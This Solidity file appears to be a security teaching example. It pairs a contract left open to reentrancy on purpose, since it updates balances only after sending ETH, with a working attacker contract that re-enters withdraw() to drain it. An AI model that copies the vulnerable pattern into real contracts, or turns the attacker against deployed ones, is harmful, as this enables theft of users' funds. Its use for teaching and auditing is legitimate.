// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/**
 * @title Vulnerable Reentrancy Contract
 * @notice This contract is INTENTIONALLY VULNERABLE to reentrancy attacks
 * @dev DO NOT USE IN PRODUCTION
 * 
 * Vulnerability: The contract updates state AFTER making an external call,
 * allowing an attacker to recursively call withdraw() before their balance is set to 0.
 */
contract VulnerableBank {
    mapping(address => uint256) public balances;
    
    event Deposit(address indexed user, uint256 amount);
    event Withdrawal(address indexed user, uint256 amount);
    
    /// @notice Deposit ETH into the bank
    function deposit() external payable {
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }
    
    /// @notice Withdraw all deposited ETH - VULNERABLE TO REENTRANCY
    function withdraw() external {
        uint256 balance = balances[msg.sender];
        require(balance > 0, "Insufficient balance");
        
        // VULNERABILITY: External call before state update
        (bool success, ) = msg.sender.call{value: balance}("");
        require(success, "Transfer failed");
        
        // State update happens AFTER external call
        balances[msg.sender] = 0;
        emit Withdrawal(msg.sender, balance);
    }
    
    /// @notice Get contract balance
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

/**
 * @title Reentrancy Attacker
 * @notice This contract exploits the reentrancy vulnerability
 */
contract ReentrancyAttacker {
    VulnerableBank public vulnerableBank;
    uint256 public attackCount;
    uint256 public maxAttacks = 5;
    
    constructor(address _vulnerableBankAddress) {
        vulnerableBank = VulnerableBank(_vulnerableBankAddress);
    }
    
    /// @notice Start the attack by depositing and then withdrawing
    function attack() external payable {
        require(msg.value >= 1 ether, "Need at least 1 ETH to attack");
        
        // Deposit ETH into vulnerable contract
        vulnerableBank.deposit{value: msg.value}();
        
        // Start the reentrancy attack
        attackCount = 0;
        vulnerableBank.withdraw();
    }
    
    /// @notice Fallback function that re-enters the withdraw function
    receive() external payable {
        if (attackCount < maxAttacks && address(vulnerableBank).balance >= 1 ether) {
            attackCount++;
            vulnerableBank.withdraw();
        }
    }
    
    /// @notice Withdraw stolen funds
    function withdrawStolenFunds() external {
        payable(msg.sender).transfer(address(this).balance);
    }
    
    /// @notice Get attacker contract balance
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}